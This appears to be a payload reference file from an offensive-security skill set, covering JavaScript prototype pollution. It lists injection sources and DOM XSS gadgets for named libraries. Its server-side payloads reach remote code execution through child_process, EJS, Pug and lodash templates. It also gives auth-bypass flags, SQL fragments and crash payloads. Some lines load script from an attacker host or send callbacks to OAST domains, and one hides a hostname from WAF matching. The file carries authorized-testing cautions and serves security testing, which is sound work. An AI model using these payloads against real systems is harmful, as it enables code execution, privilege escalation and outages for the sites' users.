# Prototype Pollution Payload Arsenal — `godmode-prototype-pollution`

Exhaustive source + gadget set. **Authorized testing only.** You almost always need a **source** (writes an attacker key onto a prototype) *and* a **gadget** (code that later reads that polluted property). `SKILL.md` carries the curated subset and methodology; this file is the long tail.

> Server-side PP is **stateful**: it changes the running process for every user until restart, and polluting broad properties (`toString`, `then`, `hasOwnProperty`) can crash the app. Pollute narrow, specific properties. Confirm RCE with an OAST callback before any real command.

---

## 1. Source vectors (where user input becomes object keys)

```text
# Query string (qs / express extended; Angular/jQuery param parsers)
?__proto__[x]=y
?__proto__.x=y
?constructor[prototype][x]=y
?a[__proto__][x]=y
# JSON body (server-side merges, config import, body-parser)
{"__proto__":{"x":"y"}}
{"constructor":{"prototype":{"x":"y"}}}
{"__proto__.x":"y"}                         # some path-set libs split on "."
{"a":{"__proto__":{"x":"y"}}}               # recursive-wrapper
# URL fragment (client-only; never sent to server)
#__proto__[x]=y
#constructor[prototype][x]=y
# Other shapes
form-urlencoded:  __proto__[x]=y
YAML/TOML config merged into options
# YAML merge key (js-yaml < 4.1.1 / < 3.14.2, CVE-2025-64718): a "<<" merge carrying __proto__
# multipart/form-data field names (nested-form parsers):
name="__proto__[x]"      name="a.__proto__.x"     # parse-nested-form-data CVE-2026-45302, AdonisJS CVE-2026-25754
# property-path / reference resolvers: __proto__ / constructor segments in $ref, a.b.c, a:b:c
"$1:__proto__:then"   "$1:constructor:constructor"   # React2Shell (CVE-2025-55182) path shapes
```

### Vulnerable sink shapes to grep (source review)

```text
_.merge / _.mergeWith / _.defaultsDeep         (old lodash)
_.set / _.setWith / objectPath.set / dot-prop set
deep-extend / deepmerge / merge-deep / node.extend (unsafe versions)
Object.assign used recursively by hand
JSON.parse(x) then spread/merged into config/options
qs.parse(querystring)  with extended:true
hoek.applyToDefaults / Hoek.merge (older hapi)
```

---

## 2. Detection oracles

### Client-side (DOM)

```javascript
// inject ?__proto__[probe]=x then, in console, read off a FRESH object:
Object.prototype.probe      // "x" == polluted
({}).probe                  // "x"
const o={}; o.probe         // "x"  -- NOT the object you injected into
```

### Server-side (no console — use behavioural oracles)

```text
{"__proto__":{"json spaces":10}}   # Express <= 4.17.3 only (fixed in 4.17.4): JSON gains indentation; read Raw
{"__proto__":{"status":555}}       # must be 400-599; then send MALFORMED JSON so http-errors uses it
{"__proto__":{"content-type":"application/json; charset=utf-7"}}   # then reflected "+AGYAbwBv-" decodes to "foo"
{"__proto__":{"exposedHeaders":["ppcanary"]}}   # cors module: shows up in Access-Control-Expose-Headers
{"__proto__":{"head":true}}        # OPTIONS response: HEAD drops out of Allow
{"__proto__":{"parameterLimit":1}} # qs: only the first query parameter is parsed afterwards
{"__proto__":{"canary":"ppcanary"}}# ppcanary appears on unrelated response objects
```

Oracles from PortSwigger's server-side PP research (2023-02) and Academy. Automate with PortSwigger's **Server-Side Prototype Pollution Scanner** BApp and Doyensec's **Prototype Pollution Gadgets Finder**; DOM Invader is client-side only.

---

## 3. Client-side PP → DOM XSS gadgets

Library-specific; confirm the library/version, then test its gadget (BlackFan's catalog is the reference).

```text
# Script / resource loaders
?__proto__[src]=data:,alert(document.domain)
?__proto__[url]=//attacker/x.js
?__proto__[baseURL]=//attacker        ?__proto__[base]=//attacker
# Sanitizer-disabling (then land otherwise-sanitised HTML)
?__proto__[sanitize]=false
?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src     # DOMPurify <= 2.0.12 (BlackFan)
?__proto__[*][]=onload                                                 # sanitize-html (BlackFan)
?__proto__[*%20ONERROR]=1&__proto__[*%20SRC]=1                          # Google Closure sanitizer (BlackFan)
?__proto__[CLOSURE_BASE_PATH]=data:,alert(1)//                          # Google Closure loader (BlackFan)
?__proto__[srcdoc][]=<script>alert(1)</script>                          # reCAPTCHA (BlackFan)
# Analytics / callbacks
?__proto__[hitCallback]=alert(document.domain)        # Google Analytics
?__proto__[sequence]=alert(document.domain)-          # Google Tag Manager (trailing "-" needed; PortSwigger 2022)
?__proto__[event_callback]=alert(document.domain)     # Google Tag Manager -> setTimeout
# jQuery (old) $.get gadget needs the companion jquery key (BlackFan)
?__proto__[context]=<img/src/onerror%3dalert(1)>&__proto__[jquery]=x
?__proto__[div][0]=...
# Template/config-driven innerHTML sinks
?__proto__[template]=<img src=x onerror=alert(1)>      # Vue (BlackFan lists a <script> variant)
```

DOM Invader v3 (Burp 2026.12.2+, PortSwigger Research 2026-12-11) scans for these automatically: it records which properties the page reads from `Object.prototype`, pollutes them in hidden frames, and reports the sink with an exploit. Add a custom pollution template when the app's parser uses a non-standard syntax (templates are tried in the query string and the hash).

Fragment delivery (`#__proto__[...]`) is stealthier and works even when the server sanitises bodies.

---

## 4. Server-side PP → RCE gadgets

Always gate behind an OAST callback (`nslookup <id>.oast.site`) before any real command.

### child_process spawn/exec options (Silent Spring class)

```json
// 1. OAST detection (PortSwigger): on the next child-process spawn the inspector resolves your host.
//    The "" splits keep the full hostname out of the request body (and out of naive WAF matches).
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=<id>.oastify.com\"\".oastify\"\".com"}}
// 2. fork(): NODE_OPTIONS makes node load /proc/self/cmdline, i.e. the polluted argv0, as JS (HackTricks)
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/cmdline","argv0":"console.log(require(\"child_process\").execSync(\"nslookup <id>.oast.site\").toString())//"}}
// 3. same via /proc/self/environ: needs an env key that holds the JS line (HackTricks)
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ","env":{"EVIL":"console.log(require(\"child_process\").execSync(\"nslookup <id>.oast.site\").toString())//"}}}
// 4. fork() execArgv (PortSwigger Academy)
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
// 5. execSync shell + input: the shell must read commands from stdin (PortSwigger Academy)
{"__proto__":{"shell":"vim","input":":! nslookup <id>.oast.site\n"}}
```

Version note: HackTricks reports that Node changed the default `options` of child_process functions to a frozen empty object (present from about v18.4.0), so `spawn`/`spawnSync` gadgets only fire where the app passes its own options object; `fork` and `exec*` remain the usual route. Never pollute an inspector that listens (`--inspect=0.0.0.0`): it exposes a debugger with code execution on the client's host.

### Template-engine compile-option gadgets

```json
// EJS outputFunctionName — ejs < 3.1.7 only (identifier-validated after CVE-2022-29078)
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('nslookup <id>.oast.site');//"}}
// EJS escapeFunction + client — ejs < 3.1.10. From 3.1.10 (CVE-2024-33883 fix) EJS copies only own
// options into a null-prototype object, so polluted Object.prototype options are ignored.
{"__proto__":{"client":true,"escapeFunction":"1;return process.mainModule.require('child_process').execSync('nslookup <id>.oast.site')"}}
// Pug AST injection (posix, po6ix.github.io/AST-Injection) via an unflatten-style source;
// the value lands in pug_debug_line. Check the target version: later pug adds a numeric line check.
{"__proto__.block":{"type":"Text","line":"process.mainModule.require('child_process').execSync('nslookup <id>.oast.site')"}}
// Handlebars (old versions, posix): AST gadget — pollute type:"Program" plus a body MustacheStatement whose
// params hold a NumberLiteral with a non-numeric value; posix reports newer Handlebars as safe.
// lodash _.template — sourceURL option is concatenated into the compiled source
{"__proto__":{"sourceURL":"\u2028\u2029process.mainModule.require('child_process').execSync('nslookup <id>.oast.site')"}}
```

### Module-resolution / require gadgets

```text
{"__proto__":{"main":"/tmp/evil.js"}}               # require("pkg") for a package whose package.json has no "main"
# relative-require variants use other keys (HackTricks lists exports, "1", data, path, name);
# pair with a file on disk that spawns a process on import. Described in Silent Spring & GHunter.
```

### Library gadgets without RCE (OOB proof, Doyensec 2024-02-17)

```json
{"__proto__":{"baseURL":"https://<id>.oast.site"}}                          // axios relative requests -> you
{"__proto__":{"proxy":{"protocol":"http","host":"<id>.oast.site","port":80}}} // axios via your proxy
{"__proto__":{"cc":"pp@<id>.oast.site"}}   {"__proto__":{"bcc":"pp@<id>.oast.site"}}   // nodemailer
// clean up afterwards with a null payload: {"__proto__":{"baseURL":{}}}
```

The MongoDB Node driver read `extraOptions.mongocryptdSpawnPath` / `mongocryptdSpawnArgs` without own-property checks (reported on mongodb 6.6.2, infosecwriteups 2024-06-17; vendor closed it as informative): a spawn gadget when auto-encryption is used.

Gadget availability is **version-pinned** — enumerate with the GHunter/Dasty findings and the server-side scanner rather than assuming one is present.

---

## 5. Server-side PP → auth / logic / injection

```json
{"__proto__":{"isAdmin":true}}
{"__proto__":{"role":"admin"}}
{"__proto__":{"authenticated":true}}
{"__proto__":{"verified":true}}
{"__proto__":{"isPremium":true}}
{"__proto__":{"__defineGetter__":"..."}}            // accessor gadgets
// Pollute a property that becomes a query fragment / command arg:
{"__proto__":{"sort":"id;DROP ..."}}                // only where the key reaches a query builder -> see godmode-sqli
{"__proto__":{"limit":"1 UNION SELECT ..."}}
```

These fire when application code reads a property it assumes is absent/false. Map authz checks (`godmode-access-control`) to find truthy-flag gadgets.

---

## 6. DoS gadgets (report-only; can crash the process)

```json
{"__proto__":{"then":1}}             // breaks promise handling across the app
{"__proto__":{"toString":{}}}        // breaks string coercion
{"__proto__":{"length":0}}           // array-like confusion
```

Related CVE primitives (report-only): lodash `_.unset` / `_.omit` crafted paths **delete** prototype methods (CVE-2025-13465, lodash < 4.17.23); `@fastify/busboy` crashes on a part header named `__proto__` / `constructor` (CVE-2026-19481, 1.0.0-3.2.0); parse-server dot-notation keys corrupt a process-wide built-in (CVE-2026-121965).

Use these only to *demonstrate* availability on reversible targets; they break the running process for all users.

---

## 7. Tooling quick reference

```bash
# Client-side: Burp DOM Invader v3 (client-side only): enable, reload, "Scan for gadgets"; custom templates.
# Server-side: PortSwigger "Server-Side Prototype Pollution Scanner" BApp; Doyensec "Prototype Pollution
#              Gadgets Finder" (OOB gadgets + null-payload clean-up).
ppmap   https://target/            # client-side only: query/hash sources, known gadgets fingerprinted
ppfuzz  -u https://target/         # client-side only (Rust, needs Chrome/Chromium)
# Manual server oracle loop ("json spaces" works on Express <= 4.17.3; status needs a malformed body after):
for p in 'json spaces' status; do
  curl -s target -d "{\"__proto__\":{\"$p\":555}}" -H 'content-type: application/json'
  curl -s target -d '{"broken":' -H 'content-type: application/json' -o /dev/null -w '%{http_code}\n'; done
```

---

## 8. Adjacent: Python class pollution

```json
{"__class__":{"__getattribute__":"1337"}}     // report-only DoS probe (Pyrl project)
```

Recursive merge or `setattr` over attacker keys walks `__class__`, `__init__` and `__globals__`. Real cases: django-unicorn < 0.62.0 (CVE-2025-24370, `set_property_value`), DeepDiff 5.0.0-<8.6.1 (CVE-2025-58367, Delta class pollution plus a gadget that widens the pickle allow-list, leading to RCE). Pyrl (Liu et al., IEEE S&P 2026) reports 47 zero-days from a scan of 671K packages: https://class-pollution.github.io/
